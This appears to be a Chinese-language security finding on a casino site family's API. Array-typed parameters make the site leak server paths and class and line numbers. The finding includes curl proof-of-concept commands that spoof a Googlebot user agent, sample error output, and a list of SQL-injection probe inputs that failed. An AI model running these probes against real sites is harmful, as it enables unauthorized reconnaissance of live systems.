# safecasino 系主站 /api/page/* 数组参数 → 未捕获 TypeError 泄露绝对源码路径与类名行号

## 前置

- 零凭据、零 Cookie、零 Token。
- UA 必须是 **Googlebot**（`Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)`），
  普通浏览器 UA 会被 geo 中间件落到 region 页，造成假阴性。
- 必须 `--noproxy '*'` 直连（走平台代理会在 TLS 层被切断：curl code=000）。

## 核心 PoC（一击定性，4 个 handler 同 md5）

```bash
curl -sS --noproxy '*' -A 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)' \
  'https://<target>/api/page/get?pageUrl[]=/index'
```

```
HTTP/1.1 500 / 405B / md5=48560c7cbb90
{"error":true,"status":"error","code":500,
 "data":"Argument 1 passed to str_contains() must be of the type string or null, array given, called in /app/src/Service/Preview/LandingPreviewDetectionService.php on line 34",
 "message":"同上"}
```

同一 md5 `48560c7cbb90` 亦复现于（说明同一 Service 被多个匿名 handler 共享消费，属服务层通用入口）：

- `GET /api/page/availability?pageUrl[]=/&country=de` → 500 / 405B
- `GET /api/page/contents/get?pageUrl[]=/x` → 500 / 405B
- `GET /api/page/get-page-by-label?pageUrl[]=/index` → 500 / 405B

## 同族第二处手工消费点（可系统化测绘）

```bash
curl -sS --noproxy '*' -A '<Googlebot UA>' \
  'https://<target>/api/banner-placeholder/get?frontendIdentifier=main-banner&groupIds[]=1'
```

```
HTTP/1.1 500 / 503B
Argument 1 passed to App\Controller\Api\BannerPlaceholderController::parseGroupIds()
must be of the type string or null, array given,
called in /app/src/Controller/Api/BannerPlaceholderController.php on line 269
```

## 判据分层（区分「此路不通」与「被墙」）

1. **数组形态是把参数提升到框架类型约束之外的可靠原语**：字符串参数被传入手工函数即抛 TypeError 并带路径 —— 本条命中。
2. **整型参数同手法得到的是安全拒绝**（分层对照成立，排除统一拦截层伪造）：

```bash
curl -sS --noproxy '*' -A '<Googlebot UA>' 'https://<target>/api/page/get?pageId[]=1'
# → 400 / 167B / md5 8a9edcd3257a
# {"error":true,"code":400,"data":"Wrong parameter type. Expected int, provided array."}
```

3. **阴性/阳性对照**：`/api/__nope_<随机>__` 为应用层真死；同刻 `/api/page/list` 返回 200 / 341913B 正常业务数据。

## 影响边界（诚实声明）

- 泄露内容：服务器**绝对路径** + 应用内部**类名/方法名/行号**。
- **不含**：源码正文、凭据、SQL 语句、表结构。
- 价值：给后续工作一张服务端代码结构地图（Service 层 `LandingPreviewDetectionService`、
  Controller 层两个 parse 点），并可作为参数面测绘原语。
- 未取得任何身份、未进入后台、未触达资金面 ⇒ 定 **low（info-expose）**。

## 同批全阴（别再重复走）

对已知全部 string 消费点投递：
单引号/双引号/反斜杠/`%bf%27`/300 字符/`1e309`/无空格布尔对（`/**/` 与 `%09` 各两版各 ≥2 次）/通配符 `%` 与 `_`，
涉及 handler：`blocks/get key`、`redirect/get path`、`page/get pageUrl`、`page/get-page-by-label label`、
`page/availability pageUrl+country`、`v2/config/bootstrap pageUrl+country`、
`v2/translation/get locale+culture`、`page/contents/get pageUrl`。
结果：全部与基线**逐字节同构**，无 SQLSTATE/表名列名/Doctrine SQL、无时间盲；`%` 与 `_` 不按 LIKE 展开
⇒ 这些 handler 走精确等值参数绑定，SQL 注入此路不通（非被墙）。

## 失败常见原因

| 现象 | 原因 |
|---|---|
| 返回 region/落地页 | UA 不是 Googlebot，被 geo 中间件改写 |
| HTTP 000 / TLS 告警 | 走了代理，改 `--noproxy '*'` |
| 400 而不是 500 | 该参数是整型（框架解析层直接拒），换字符串参数名 |
| 500 但 body 是通用错误页 | 该站点关了 display_errors 或框架统一包装，不是本条缺陷 |